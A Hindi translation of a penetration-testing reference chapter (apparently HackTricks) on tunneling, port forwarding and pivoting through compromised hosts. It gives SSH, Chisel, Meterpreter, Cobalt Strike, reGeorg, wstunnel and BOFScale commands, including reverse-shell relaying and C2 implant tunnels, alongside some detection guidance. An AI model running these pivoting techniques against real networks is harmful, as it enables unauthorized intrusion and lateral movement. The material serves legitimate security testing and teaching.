# <span class="translation-source-anchor" id="tunneling-and-port-forwarding"></span>टनलिंग और पोर्ट फ़ॉरवर्डिंग

{{#include ../banners/hacktricks-training.md}}

किसी स्थानीय HTTP या TCP सेवा को सार्वजनिक रिले के ज़रिए उपलब्ध कराने के लिए, [स्थानीय सेवाओं को इंटरनेट पर उपलब्ध कराना](expose-local-to-the-internet.md) देखें। यह अध्याय होस्टों के बीच फ़ॉरवर्डिंग और पिवटिंग के बारे में है।

## <span class="translation-source-anchor" id="nmap-tip"></span>Nmap सुझाव

> [!WARNING]
> Nmap का प्रॉक्सी समर्थन केवल TCP कनेक्शनों तक सीमित है और पिंग, पोर्ट या OS-पहचान स्कैन पर इसका कोई असर नहीं पड़ता। जब स्कैनर SOCKS प्रॉक्सी के पीछे हो, तो **होस्ट डिस्कवरी बंद करें** (`-Pn`) और **TCP कनेक्ट स्कैन** (`-sT`) का उपयोग करें।<sup>[[5]](#references)</sup>

## **Bash**

**होस्ट -> जंप -> InternalA -> InternalB**

अंतिम कमांड खाते और WinRM होस्ट की पहचान करने के लिए Evil-WinRM के `-u` और `-i` विकल्पों का उपयोग करती है; WinRM का डिफ़ॉल्ट पोर्ट 5985 है।<sup>[[4]](#references)</sup>

```bash
# On the jump server connect the port 3333 to the 5985
mknod backpipe p;
nc -lvnp 5985 0<backpipe | nc -lvnp 3333 1>backpipe

# On InternalA accessible from Jump and can access InternalB
## Expose port 3333 and connect it to the winrm port of InternalB
exec 3<>/dev/tcp/internalB/5985
exec 4<>/dev/tcp/Jump/3333
cat <&3 >&4 &
cat <&4 >&3 &

# From the host, you can now access InternalB from the Jump server
evil-winrm -u username -i Jump
```

## **SSH**

OpenSSH अपने एन्क्रिप्टेड चैनल के ज़रिए X11 कनेक्शन, मनमाने TCP पोर्ट और Unix-डोमेन सॉकेट फ़ॉरवर्ड कर सकता है।<sup>[[6]](#references)</sup>

SSH ग्राफ़िकल कनेक्शन (X)

`-Y` विश्वसनीय X11 फ़ॉरवर्डिंग सक्षम करता है और `-C` फ़ॉरवर्ड किए गए डेटा के लिए संपीड़न का अनुरोध करता है।<sup>[[6]](#references)</sup>

```bash
ssh -Y -C <user>@<ip> #-Y is less secure but faster than -X
```

### <span class="translation-source-anchor" id="remote-port2port"></span>रिमोट Port2Port

SSH सर्वर में नया पोर्ट खोलें --> अन्य पोर्ट

रिमोट (`-R`) फ़ॉरवर्डिंग SSH सर्वर पर सुनती है और स्थानीय तरफ़ से जुड़ती है; स्पष्ट बाइंड पता तय करता है कि कौन-से इंटरफ़ेस उस लिसनर तक पहुँच सकते हैं।<sup>[[6]](#references)</sup>

```bash
ssh -R 0.0.0.0:10521:127.0.0.1:1521 user@10.0.0.1 #Local port 1521 accessible in port 10521 from everywhere
```

```bash
ssh -R 0.0.0.0:10521:10.0.0.1:1521 user@10.0.0.1 #Remote port 1521 accessible in port 10521 from everywhere
```

### Port2Port

स्थानीय पोर्ट --> समझौता किया गया होस्ट (SSH) --> Third_box:Port

लोकल (`-L`) फ़ॉरवर्डिंग क्लाइंट पर सुनती है और SSH सर्वर वाली तरफ़ से गंतव्य से जुड़ती है।<sup>[[6]](#references)</sup>

```bash
ssh -i ssh_key <user>@<ip_compromised> -L <attacker_port>:<ip_victim>:<remote_port> [-p <ssh_port>] [-N -f]  #This way the terminal is still in your host
#Example
sudo ssh -L 631:<ip_victim>:631 -N -f -l <username> <ip_compromised>
```

### <span class="translation-source-anchor" id="port2hostnet-proxychains"></span>पोर्ट2होस्टनेट (proxychains)

स्थानीय पोर्ट --> समझौता किया गया होस्ट (SSH) --> कहीं भी

डायनेमिक (`-D`) फ़ॉरवर्डिंग एक स्थानीय SOCKS4/SOCKS5 लिसनर बनाती है, जिसके कनेक्शन रिमोट तरफ़ से खोले जाते हैं।<sup>[[6]](#references)</sup>

```bash
ssh -f -N -D <attacker_port> <username>@<ip_compromised> #All sent to local port will exit through the compromised server (use as proxy)
```

### <span class="translation-source-anchor" id="multi-hop-with-proxyjump"></span>ProxyJump के साथ मल्टी-हॉप

`-J`/`ProxyJump` कॉमा से अलग किए गए एक या अधिक जंप होस्टों के ज़रिए लक्ष्य से जुड़ता है। फ़ॉरवर्डिंग विकल्प अंतिम SSH कनेक्शन से जुड़े रहते हैं, इसलिए नीचे दिया गया SOCKS लिसनर गंतव्यों से `internal-target` से जुड़ता है, पहले बैस्टियन से नहीं। इससे जंप होस्ट में लॉग इन करके वहाँ दूसरा SSH क्लाइंट शुरू करने की ज़रूरत नहीं पड़ती।<sup>[[6]](#references)</sup>

```bash
# Reach the final SSH server through two bastions
ssh -J user1@jump1:22,user2@jump2:22 user3@internal-target

# Create a local SOCKS proxy whose connections exit from internal-target
ssh -J user1@jump1,user2@jump2 -N -D 127.0.0.1:1080 user3@internal-target
```

जंप मशीनों के लिए होस्ट-विशिष्ट विकल्प `~/.ssh/config` में रखें; गंतव्य के लिए कमांड लाइन पर दिए गए कॉन्फ़िगरेशन मध्यवर्ती होस्ट पर अपने-आप लागू नहीं होते।<sup>[[6]](#references)</sup>

### <span class="translation-source-anchor" id="reverse-port-forwarding"></span>रिवर्स पोर्ट फ़ॉरवर्डिंग

यह DMZ के ज़रिए आंतरिक होस्ट से आपके होस्ट तक रिवर्स शेल पाने के लिए उपयोगी है:

सर्वर की `GatewayPorts` सेटिंग नियंत्रित करती है कि रिमोट फ़ॉरवर्ड लूपबैक के अलावा किसी अन्य पते से भी बाइंड हो सकता है या नहीं; इसका डिफ़ॉल्ट मान `no` है।<sup>[[7]](#references)</sup>

```bash
ssh -i dmz_key -R <dmz_internal_ip>:443:0.0.0.0:7000 root@10.129.203.111 -vN
# Now you can send a rev to dmz_internal_ip:443 and capture it in localhost:7000
# Note that port 443 must be open
# Also, remmeber to edit the /etc/ssh/sshd_config file on Ubuntu systems
# and change the line "GatewayPorts no" to "GatewayPorts yes"
# to be able to make ssh listen in non internal interfaces in the victim (443 in this case)
```

### <span class="translation-source-anchor" id="vpn-tunnel"></span>VPN-टनल

यह रूट-आधारित उदाहरण दोनों होस्ट पर टनल डिवाइस बनाता है। सर्वर को tun फ़ॉरवर्डिंग की अनुमति देनी होगी और चुने गए खाते को tun डिवाइस तक पहुँच होनी चाहिए; यहाँ `PermitRootLogin yes` सेट करना `root` खाते का उपयोग करने का एक तरीका है।<sup>[[6]](#references)[[7]](#references)</sup>\
`PermitRootLogin yes`\
`PermitTunnel yes`

```bash
ssh root@server -w any:any #This will create Tun interfaces in both devices
ip addr add 1.1.1.2/32 peer 1.1.1.1 dev tun0 #Client side VPN IP
ip link set tun0 up #Activate the client side network interface
ip addr add 1.1.1.1/32 peer 1.1.1.2 dev tun0 #Server side VPN IP
ip link set tun0 up #Activate the server side network interface
```

सर्वर की ओर फ़ॉरवर्डिंग सक्षम करें

```bash
echo 1 > /proc/sys/net/ipv4/ip_forward
iptables -t nat -A POSTROUTING -s 1.1.1.2 -o eth0 -j MASQUERADE
```

क्लाइंट की ओर नया रूट सेट करें

```
route add -net 10.0.0.0/16 gw 1.1.1.1
```

> [!NOTE]
> **सुरक्षा – Terrapin Attack (CVE-2023-48795)**  
> OpenSSH 9.6 में Terrapin के शुरुआती-ट्रांसपोर्ट अखंडता हमले का मुकाबला करने के लिए strict-KEX एक्सटेंशन जोड़ा गया। जहाँ संभव हो, दोनों पीयर अपडेट करें और पुराने इम्प्लीमेंटेशन के लिए विक्रेता के निर्देशों का पालन करें; केवल संस्करण के आधार पर यह न मानें कि फ़ॉरवर्ड किया गया चैनल सुरक्षित है।<sup>[[8]](#references)</sup>

## SSHUTTLE

आप किसी होस्ट के ज़रिए **सबनेटवर्क** तक का सारा **ट्रैफ़िक** **ssh** से **टनल** कर सकते हैं।\
उदाहरण के लिए, 10.10.10.0/24 पर जाने वाला सारा ट्रैफ़िक फ़ॉरवर्ड करना

`sshuttle` SSH पर पारदर्शी प्रॉक्सी उपलब्ध कराता है और नीचे दिखाए अनुसार सबनेट चुनने तथा कस्टम SSH कमांड इस्तेमाल करने की सुविधा देता है।<sup>[[9]](#references)</sup>

```bash
pip install sshuttle
sshuttle -r user@host 10.10.10.10/24
```

निजी कुंजी से कनेक्ट करें

```bash
sshuttle -D -r user@host 10.10.10.10 0/0 --ssh-cmd 'ssh -i ./id_rsa'
# -D : Daemon mode
```

## Meterpreter

Metasploit का `portfwd` स्थानीय और रिमोट फ़ॉरवर्डिंग का समर्थन करता है, जबकि इसका SOCKS प्रॉक्सी मॉड्यूल सेशन रूट या `autoroute` के साथ काम करने के लिए है और इन उदाहरणों में डिफ़ॉल्ट रूप से पोर्ट 1080 पर सुनता है।<sup>[[10]](#references)[[11]](#references)[[12]](#references)</sup>

### Port2Port

स्थानीय पोर्ट --> समझौता किया गया होस्ट (सक्रिय सेशन) --> Third_box:Port

```bash
# Inside a meterpreter session
portfwd add -l <attacker_port> -p <Remote_port> -r <Remote_host>
```

### SOCKS

```bash
background# meterpreter session
route add <IP_victim> <Netmask> <Session> # (ex: route add 10.10.10.14 255.255.255.0 8)
use auxiliary/server/socks_proxy
run #Proxy port 1080 by default
echo "socks4 127.0.0.1 1080" > /etc/proxychains.conf #Proxychains
```

एक और तरीका:

```bash
background #meterpreter session
use post/multi/manage/autoroute
set SESSION <session_n>
set SUBNET <New_net_ip> #Ex: set SUBNET 10.1.13.0
set NETMASK <Netmask>
run
use auxiliary/server/socks_proxy
set VERSION 4a
run #Proxy port 1080 by default
echo "socks4 127.0.0.1 1080" > /etc/proxychains.conf #Proxychains
```

## <span class="translation-source-anchor" id="cobalt-strike"></span>कोबाल्ट स्ट्राइक

Cobalt Strike का Beacon, Beacon के ज़रिए SOCKS4a/SOCKS5 कनेक्शन रिले कर सकता है; `rportfwd` समझौता किए गए होस्ट पर बाइंड करता है, जबकि `rportfwd_local` Cobalt Strike क्लाइंट से गंतव्य कनेक्शन शुरू करता है।<sup>[[13]](#references)[[14]](#references)</sup>

### <span class="translation-source-anchor" id="socks-proxy"></span>SOCKS प्रॉक्सी

Team Server में उन इंटरफ़ेस पर एक पोर्ट खोलें जिनसे Beacon के ज़रिए ट्रैफ़िक रूट होना चाहिए।<sup>[[13]](#references)</sup>

```bash
beacon> socks 1080
[+] started SOCKS4a server on: 1080

# Set port 1080 as proxy server in proxychains.conf
proxychains nmap -n -Pn -sT -p445,3389,5985 10.10.17.25
```

### rPort2Port

> [!WARNING]
> इस मामले में, **पोर्ट Beacon होस्ट पर खोला जाता है**, Team Server पर नहीं, और ट्रैफ़िक Team Server को भेजा जाता है और वहाँ से निर्दिष्ट होस्ट:पोर्ट पर।<sup>[[14]](#references)</sup>

```bash
rportfwd [bind port] [forward host] [forward port]
rportfwd stop [bind port]
```

रिवर्स-फ़ॉरवर्डिंग मैनुअल में यह व्यवहार दर्ज है:<sup>[[14]](#references)</sup>

- Beacon का रिवर्स पोर्ट फ़ॉरवर्ड **ट्रैफ़िक को Team Server तक टनल करने के लिए बनाया गया है, अलग-अलग मशीनों के बीच रिले करने के लिए नहीं**।
- ट्रैफ़िक **Beacon के C2 ट्रैफ़िक के भीतर टनल किया जाता है**, जिसमें P2P लिंक भी शामिल हैं।
- ऊँचे पोर्ट आमतौर पर विशेषाधिकार-प्राप्त पोर्ट पर लागू पाबंदियों से बच जाते हैं, लेकिन लक्ष्य OS की नीति और पहले से चल रहे लिसनर फिर भी लागू होते हैं।

### <span class="translation-source-anchor" id="rport2port-local"></span>rPort2Port लोकल

> [!WARNING]
> इस मामले में, **पोर्ट Beacon होस्ट पर खोला जाता है**, Team Server पर नहीं, और **ट्रैफ़िक Cobalt Strike क्लाइंट को भेजा जाता है** (Team Server को नहीं) और वहाँ से निर्दिष्ट होस्ट:पोर्ट पर।<sup>[[14]](#references)</sup>

```bash
rportfwd_local [bind port] [forward host] [forward port]
rportfwd_local stop [bind port]
```

## <span class="translation-source-anchor" id="yggdrasil-userspace-overlay-with-yggstack"></span>yggstack के साथ Yggdrasil यूज़रस्पेस ओवरले

[Yggstack](https://github.com/yggdrasil-network/yggstack), TUN इंटरफ़ेस या एडमिनिस्ट्रेटर विशेषाधिकारों के बिना Yggdrasil के एन्क्रिप्टेड IPv6 मेश से जुड़ता है। यह ओवरले में कनेक्शन के लिए एक लोकल SOCKS5 लिसनर और दोनों दिशाओं में TCP फ़ॉरवर्डिंग उपलब्ध कराता है।<sup>[[64]](#references)</sup> किसी पिवट को कॉन्फ़िगर किए गए पीयर तक पहुँचने में सक्षम होना चाहिए, और ओवरले पते तक पहुँचने के लिए ऑपरेटर एंडपॉइंट को भी मेश से जुड़ना होगा।<sup>[[65]](#references)</sup>

कॉन्फ़िगरेशन जनरेट करें और इसके `Peers` सेक्शन में पहुँच योग्य पीयर URI जोड़ें, फिर SOCKS लिसनर या रिमोट-पोर्ट एक्सपोज़र मोड चुनें।<sup>[[64]](#references)[[65]](#references)</sup> बाद वाला, `127.0.0.1:8080` से बँधी सेवा को, सामान्य इंटरनेट पर नहीं बल्कि नोड के Yggdrasil पते के पोर्ट `18080` पर उपलब्ध कराता है। सार्वजनिक मेश पर, ओवरले के अन्य नोड उजागर की गई सेवा तक पहुँच सकते हैं, इसलिए पीयर कनेक्शन को एक्सेस-कंट्रोल की सीमा नहीं माना जा सकता।<sup>[[64]](#references)[[66]](#references)</sup> नीचे दिए गए कमांड एक ही नोड को चलाने के वैकल्पिक तरीके हैं।<sup>[[64]](#references)</sup>

```bash
./yggstack -genconf > yggdrasil.conf
# Add a peer URI to the Peers section of yggdrasil.conf first.
./yggstack -useconffile yggdrasil.conf -socks 127.0.0.1:1080
./yggstack -useconffile yggdrasil.conf -remote-tcp 18080:127.0.0.1:8080
```

Go एजेंट अलग `yggstack` प्रोसेस शुरू करने के बजाय यूज़रस्पेस स्टैक को एम्बेड कर सकता है। ESET ने एक ऐसा कार्यान्वयन दर्ज किया जिसमें हर बार शुरू होने पर एक नई Ed25519 पहचान बनाई जाती थी, जिससे उसका ओवरले IPv6 पता बदल जाता था, और नोड का खुलासा होने वाला मेटाडेटा सीमित करने के लिए खाली `NodeInfo` तथा `NodeInfoPrivacy` सेट किए जाते थे। यह मेश के भीतर एक HTTPS एंडपॉइंट से संचार करता था और अपने ओवरले पते पर एक लोकल TCP लिसनर उपलब्ध करा सकता था।<sup>[[64]](#references)[[67]](#references)</sup>

ओवरले, सामान्य ईग्रेस दृश्य से अंतिम गंतव्य को छिपा सकता है, लेकिन पीयर कनेक्शनों या सीधे पीयर को दिखाई देने वाले स्रोत IP को नहीं। Yggdrasil गुमनामी प्रदान नहीं करता।<sup>[[66]](#references)[[67]](#references)</sup> एन्क्रिप्टेड ट्रांसपोर्ट और गुमनामी के बीच का अंतर जानने के लिए [नेटवर्क गोपनीयता और अनाम कनेक्टिविटी](../privacy/network-privacy-and-anonymous-connectivity.md) देखें।

## <span class="translation-source-anchor" id="tailcat-accountless-userspace-tcp-forwarding"></span>Tailcat: बिना खाते के यूज़रस्पेस TCP फ़ॉरवर्डिंग

Tailcat, Tailscale के कंट्रोल प्लेन के बिना उसके WireGuard/NAT-traversal/DERP डेटा प्लेन का उपयोग करता है। इसके लिए न तो Tailscale खाते की आवश्यकता है, न ही एडमिनिस्ट्रेटर विशेषाधिकारों की, और यह होस्ट रूट इंस्टॉल नहीं करता या DNS में बदलाव नहीं करता। [Tailscale Serve/Funnel](expose-local-to-the-internet.md#tailscale-funnel--serve) या इन-प्रोसेस [BOFScale tailnet](#bofscale---cdn-fronted-in-process-tailnet) के विपरीत, सर्वर *tailcat address* को अलग माध्यम से साझा करता है। क्लाइंट उस पते का उपयोग करके रिमोट नोड द्वारा उपलब्ध कराए गए पोर्ट तक पहुँचता है।<sup>[[62]](#references)</sup>

रिमोट नोड पर पोर्ट `4444` पर पहले से सुन रही TCP सेवा के लिए, वहाँ `serve` शुरू करें और उसका दिखाया गया पता क्लाइंट पर `forward` को दें। दूसरा कमांड डिफ़ॉल्ट रूप से `127.0.0.1:18080` से बाइंड होता है, इसलिए केवल सामान्य TCP सॉकेट का समर्थन करने वाली स्थानीय प्रक्रिया उस लूपबैक पोर्ट से जुड़ सकती है, जबकि Tailcat उसका ट्रैफ़िक रिमोट पोर्ट `4444` तक पहुँचाता है।<sup>[[62]](#references)</sup> पोर्ट नंबर Tailcat के लिए कोई विशेष नहीं हैं।<sup>[[62]](#references)</sup>

```bash
# Remote node with a service on localhost:4444
tailcat serve 4444
# Client node; replace the placeholder with the address printed above
tailcat forward <tc-address> 18080:4444
```

इस पते में सर्वर की WireGuard सार्वजनिक कुंजी और, वर्तमान रिलीज़ में डिफ़ॉल्ट रूप से, एक प्री-शेयर्ड कुंजी होती है। इसे क्रेडेंशियल मानें: बिना प्रतिबंध वाला सर्वर उस पीयर को स्वीकार करता है जिसे यह पता मालूम हो। सर्वर बंद होने पर अस्थायी पता काम करना बंद कर देता है। सहेजी गई `default` कुंजी से सामान्य `serve` बाद के रन में भी स्थिर पता इस्तेमाल करता है, इसलिए स्टार्टअप संदेश जाँचें और यदि पता उजागर हो सकता है, तो `serve --allow` से क्लाइंट सीमित करें।<sup>[[62]](#references)</sup>

कनेक्शन सीधे UDP पथ या DERP रिले का उपयोग कर सकते हैं। इससे समर्पित C2 डोमेन की आवश्यकता नहीं रहती, लेकिन नेटवर्क गतिविधि गायब नहीं हो जाती।<sup>[[62]](#references)[[63]](#references)</sup>

## <span class="translation-source-anchor" id="bofscale---cdn-fronted-in-process-tailnet"></span>BOFScale - CDN के सामने से संचालित इन-प्रोसेस tailnet

[BOFScale](https://github.com/NetSPI/BOFscale) TUN ड्राइवर या सेवा इंस्टॉल किए बिना, Windows C2 इम्प्लांट के भीतर संशोधित Tailscale ओवरले चलाता है। इसके तीन घटक हैं: एक असिंक्रोनस CGo `c-shared` `tailscaled` BOF-PE, स्थानीय API से संवाद करने वाला एक छोटा C++ BOF-PE, और एक असिंक्रोनस `socksportfwd` TCP-to-SOCKS5 ब्रिज।<sup>[[53]](#references)[[54]](#references)</sup>

### <span class="translation-source-anchor" id="cdn-compatible-ts2021-and-derp"></span>CDN-संगत TS2021 और DERP

Tailscale सामान्यतः Noise-आधारित TS2021 कंट्रोल चैनल और DERP रिले के लिए स्वामित्व वाले HTTP अपग्रेड का उपयोग करता है। BOFScale उन्हीं बाइट स्ट्रीम को बनाए रखता है, लेकिन उन्हें RFC 6455 WebSockets में ले जाता है, जहाँ `Sec-WebSocket-Protocol: ts2021` या `derp` का उपयोग होता है; इससे ऑपरेटर-नियंत्रित Headscale/DERP ओरिजिन ऐसे CDN के पीछे रखा जा सकता है जो केवल मानक WebSocket अपग्रेड स्वीकार करता है। पैच किया गया क्लाइंट HTTP `500` के बाद WebSockets के ज़रिए TS2021 का पुनः प्रयास करता है, HTTP `426` के बाद DERP का पुनः प्रयास करता है, और DERP WebSocket डायलर को होस्ट प्रॉक्सी कॉन्फ़िगरेशन का पालन करवाता है; BOF `TS_DEBUG_DERP_WS_CLIENT=1` सेट करता है, ताकि ज्ञात रूप से विफल होने वाला पहला प्रयास छोड़ दिया जाए।<sup>[[53]](#references)[[54]](#references)</sup>

CDN और ओरिजिन प्रॉक्सी को `/ts2021` और `/derp` के लिए WebSocket अपग्रेड सुरक्षित रखने चाहिए, `/key` को सामान्य HTTP के रूप में फ़ॉरवर्ड करना चाहिए, और आंतरिक रीड/राइट टाइमआउट बंद रखने चाहिए, क्योंकि रिले सत्र अनिश्चित काल तक खुले रह सकते हैं। दिए गए Headscale कॉन्फ़िगरेशन में `verify_clients` सक्षम है, केवल ऑपरेटर का एम्बेड किया हुआ DERP मैप प्रकाशित होता है, और Tailscale-संचालित रिले पर फ़ॉलबैक रोकने के लिए `derp.urls` खाली छोड़ा गया है।<sup>[[53]](#references)[[54]](#references)</sup>

### <span class="translation-source-anchor" id="in-process-daemon-and-named-pipe-control"></span>इन-प्रोसेस डेमन और नामित-पाइप नियंत्रण

ओवरराइड न किए जाने पर, BOF एंट्री पॉइंट `tailscaled` को `-tun=userspace-networking`, `-state mem:` और `-no-logs-no-support` के साथ शुरू करता है, फिर UUID-नाम वाला पाइप बनाता है। यह Go stdout/stderr को OS पाइप के ज़रिए Beacon आउटपुट API तक रीडायरेक्ट करता है, इसलिए पूरा डेमन और Go रनटाइम मेमोरी में बने रहते हैं, लेकिन स्टेट और लॉग किसी Tailscale डायरेक्टरी में नहीं लिखे जाते।<sup>[[53]](#references)[[54]](#references)</sup>

हल्का क्लाइंट उस पाइप पर Tailscale के HTTP/1.0 स्थानीय API को पुनः प्रस्तुत करता है। यह पाइप को `SECURITY_SQOS_PRESENT | SECURITY_IMPERSONATION` के साथ खोलता है, क्योंकि डेमॉन की `safesocket` परत पाइप क्लाइंट का प्रतिरूपण करती है, `Tailscale-Cap: 125` भेजती है, और स्थानीय API को `up`, `down`, `status`, रूट विज्ञापन और शटडाउन ऑपरेशन पर मैप करती है।<sup>[[53]](#references)[[54]](#references)</sup>

> [!WARNING]
> डेमॉन को शटडाउन करने के लिए कहने के बाद मैन्युअल रूप से मैप किए गए Go BOF-PE को अनलोड न करें: रनटाइम और गार्बेज-कलेक्टर गोरोउटीन उस मेमोरी से निष्पादन जारी रख सकते हैं जिसे लोडर अनमैप कर देता है। अंतिम सफ़ाई के लिए `tailscaled` को एक अस्थायी प्रक्रिया में चलाएँ और उस प्रक्रिया को समाप्त करें।<sup>[[54]](#references)</sup>

### <span class="translation-source-anchor" id="bridge-host-originated-traffic-through-userspace-socks5"></span>यूज़रस्पेस SOCKS5 के ज़रिए होस्ट से आने वाले ट्रैफ़िक को ब्रिज करें

इनबाउंड टेलनेट कनेक्शन और विज्ञापित सबनेट रूट यूज़रस्पेस नेटवर्क स्टैक के भीतर काम करते हैं, लेकिन प्रभावित होस्ट की सामान्य प्रक्रियाओं के पास ओवरले तक पहुँचने के लिए कोई OS रूट नहीं होता। इसलिए `socksportfwd` पीड़ित की ओर दिखने वाले TCP पोर्ट पर सुनता है, डेमॉन के `0.0.0.0:1080` लिसनर के साथ SOCKS5 `NO AUTH` पर नेगोशिएट करता है, टेलनेट गंतव्य के लिए `CONNECT` जारी करता है और दोनों दिशाओं में एसिंक्रोनस रूप से रिले करता है। जब लक्ष्य MagicDNS नाम हो, तो यह `ATYP_DOMAIN` का उपयोग करता है, जिससे `tailscaled` नाम को Windows resolver के सामने उजागर किए बिना उसका समाधान कर सके।<sup>[[53]](#references)[[54]](#references)</sup>

ऑपरेटर का एक न्यूनतम कार्यप्रवाह नीचे दिखाया गया है; ऑपरेटर नोड और इम्प्लांट, दोनों में पैच किए गए बाइनरी इस्तेमाल होने चाहिए, क्योंकि स्टॉक Tailscale इस CDN डिज़ाइन से ट्रैफ़िक नहीं भेज सकता।<sup>[[53]](#references)[[54]](#references)</sup>

```bash
HEADSCALE_HOSTNAME=<cdn-hostname> docker compose up
# Start tailscaled as an asynchronous BOF and copy its printed pipe name
tailscaled
tailscale --socket '\\.\pipe\<uuid>' up --auth-key <key> --login-server https://<cdn-hostname>
tailscale --socket '\\.\pipe\<uuid>' set --advertise-routes <victim-cidr>
socksportfwd --t <operator-magicdns-name> --tp 8888 --p 8888
```

स्थानीय फ़ॉरवर्ड से दिखने वाले ऑथेंटिकेशन लिसनर को रिले टूल से अलग रखा जा सकता है: किसी मशीन को प्रभावित होस्ट के बाइंड किए गए पोर्ट पर ऑथेंटिकेट करने के लिए बाध्य करें, फिर उसे टेलनेट के ज़रिए `ntlmrelayx` तक फ़ॉरवर्ड करें, और आगे AD CS, LDAP, HTTP, SMB या किसी अन्य संगत लक्ष्य तक रिले करें। कमज़ोरी से जुड़े चरणों के लिए [WebDAV NTLM coercion](../windows-hardening/ntlm/places-to-steal-ntlm-creds.md#webdav-auth-coercion--credential-validation-via-davclntdlldavsetcookie) और [ESC8 relay to AD CS](../windows-hardening/active-directory-methodology/ad-certificates/domain-escalation.md#ntlm-relay-to-ad-cs-http-endpoints--esc8) देखें; BOFScale केवल ट्रांसपोर्ट है।<sup>[[54]](#references)</sup>

### <span class="translation-source-anchor" id="detection"></span>पता लगाना

किसी एक कमज़ोर संकेत के बजाय इन संकेतों के संयोजन की तलाश करें: ऐसी प्रक्रिया में Go रनटाइम जो आम तौर पर Go-आधारित नहीं होती, अनुमतिपूर्ण SDDL `D:(A;;GA;;;WD)` वाला UUID पाइप, अप्रत्याशित `0.0.0.0:1080` SOCKS लिसनर, और CDN पतों से लंबे समय तक बने रहने वाले TLS WebSocket कनेक्शन। TLS निरीक्षण के दौरान `Sec-WebSocket-Protocol: derp` या `ts2021` को फ़्लैग करें, यदि उन्हें चलाने वाली प्रक्रिया अधिकृत `tailscaled` सेवा न हो। रिपॉज़िटरी के `bofscale.yar` नियम तीनों BOF-PE घटकों के लिए मेमोरी सिग्नेचर उपलब्ध कराते हैं।<sup>[[53]](#references)[[54]](#references)</sup>

## reGeorg

[https://github.com/sensepost/reGeorg](https://github.com/sensepost/reGeorg)

यह प्रोजेक्ट `tunnel.aspx`, `tunnel.ashx`, `tunnel.jsp` और `tunnel.php` जैसे वेब टनल एंडपॉइंट देता है; स्थानीय प्रॉक्सी शुरू करने से पहले कोई समर्थित एंडपॉइंट अपलोड करें।<sup>[[15]](#references)</sup>

```bash
python reGeorgSocksProxy.py -p 8080 -u http://upload.sensepost.net:8080/tunnel/tunnel.jsp
```

## Chisel

इसे [https://github.com/jpillora/chisel](https://github.com/jpillora/chisel)\
 के रिलीज़ पेज से डाउनलोड कर सकते हैं। Chisel SSH-सुरक्षित कनेक्शन का उपयोग करके HTTP पर TCP/UDP ट्रैफ़िक ले जाता है; क्लाइंट/सर्वर के संगत बिल्ड इस्तेमाल करें और चुने गए रिलीज़ के कमांड सिंटैक्स की पुष्टि करें।<sup>[[16]](#references)</sup>

### <span class="translation-source-anchor" id="socks-1"></span>सॉक्स

```bash
./chisel server -p 8080 --reverse #Server -- Attacker
./chisel-x64.exe client 10.10.14.3:8080 R:socks #Client -- Victim
#And now you can use proxychains with port 1080 (default)

./chisel server -v -p 8080 --socks5 #Server -- Victim (needs to have port 8080 exposed)
./chisel client -v 10.10.10.10:8080 socks #Attacker
```

### <span class="translation-source-anchor" id="port-forwarding"></span>पोर्ट फ़ॉरवर्डिंग

```bash
./chisel_1.7.6_linux_amd64 server -p 12312 --reverse #Server -- Attacker
./chisel_1.7.6_linux_amd64 client 10.10.14.20:12312 R:4505:127.0.0.1:4505 #Client -- Victim
```

## wstunnel

[`wstunnel`](https://github.com/erebe/wstunnel) WebSocket, HTTP/2 या WebTransport (QUIC पर HTTP/3) के ज़रिए स्टैटिक या डायनेमिक फ़ॉरवर्ड ले जाता है। मौजूदा बिल्ड TCP, UDP, Unix सॉकेट, stdio, SOCKS5, HTTP प्रॉक्सींग और Linux पारदर्शी-प्रॉक्सी लिसनर को फ़ॉरवर्ड और रिवर्स—दोनों मोड में सपोर्ट करते हैं।<sup>[[52]](#references)</sup>

### <span class="translation-source-anchor" id="reverse-socks5-pivot"></span>रिवर्स SOCKS5 पिवट

अटैकर पर सर्वर चलाएँ और `-R` के साथ पिवट को आउटबाउंड कनेक्ट करें। इस दिशा में SOCKS5 लिसनर **सर्वर** पर बनाया जाता है, जबकि अनुरोधित कनेक्शन **क्लाइंट/पिवट** नेटवर्क से शुरू होते हैं।<sup>[[52]](#references)</sup>

```bash
# Attacker: use a certificate valid for pivot.example
wstunnel server --tls-certificate cert.pem --tls-private-key key.pem wss://0.0.0.0:443

# Pivot: expose an attacker-side, loopback-only SOCKS5 listener
wstunnel client --tls-verify-certificate \
  -R 'socks5://127.0.0.1:1080' wss://pivot.example:443

# Attacker
proxychains nmap -n -Pn -sT -p 445,3389 10.10.10.0/24
```

रिवर्स स्टैटिक फ़ॉरवर्ड में भी यही दिशा होती है। उदाहरण के लिए, निम्नलिखित पिवट द्वारा पहुँच योग्य `10.10.10.20:445` को अटैकर के लूपबैक पोर्ट `8445` पर उपलब्ध कराता है:<sup>[[52]](#references)</sup>

```bash
wstunnel client --tls-verify-certificate \
  -R 'tcp://127.0.0.1:8445:10.10.10.20:445' wss://pivot.example:443
```

### <span class="translation-source-anchor" id="egress-and-transport-details"></span>ईग्रेस और ट्रांसपोर्ट का विवरण

- स्पष्ट HTTP प्रॉक्सी के ज़रिए कनेक्ट करने के लिए क्लाइंट में `-p http://user:pass@proxy:8080` जोड़ें। `curl` जैसे क्लाइंट में `socks5h://127.0.0.1:1080` का उपयोग करें (या एप्लिकेशन में प्रॉक्सी किया गया DNS सक्षम करें), ताकि आंतरिक नाम टनल के पार हल हों, न कि स्थानीय रिज़ॉल्वर तक लीक हों।<sup>[[52]](#references)</sup>
- `wss://` TLS-सुरक्षित WebSocket चुनता है। `https://` क्लाइंट HTTP/2 चुनता है, लेकिन रिवर्स प्रॉक्सी/CDN द्वारा बफ़रिंग या HTTP/1 में रूपांतरण से द्विदिश स्ट्रीम अक्सर टूट जाती है; इस मोड का परीक्षण करते समय wstunnel सर्वर को सीधे उपलब्ध कराएँ।<sup>[[52]](#references)</sup>
- `wts://` QUIC पर WebTransport चुनता है। सर्वर को `--enable-webtransport` (या `wts://` लिसन URL) के साथ शुरू करें और लिसनिंग पोर्ट पर UDP की अनुमति दें। यह मोड पारंपरिक HTTP `CONNECT` प्रॉक्सी से नहीं गुजर सकता, क्योंकि वह प्रॉक्सी TCP ले जाती है।<sup>[[52]](#references)</sup>

> [!WARNING]
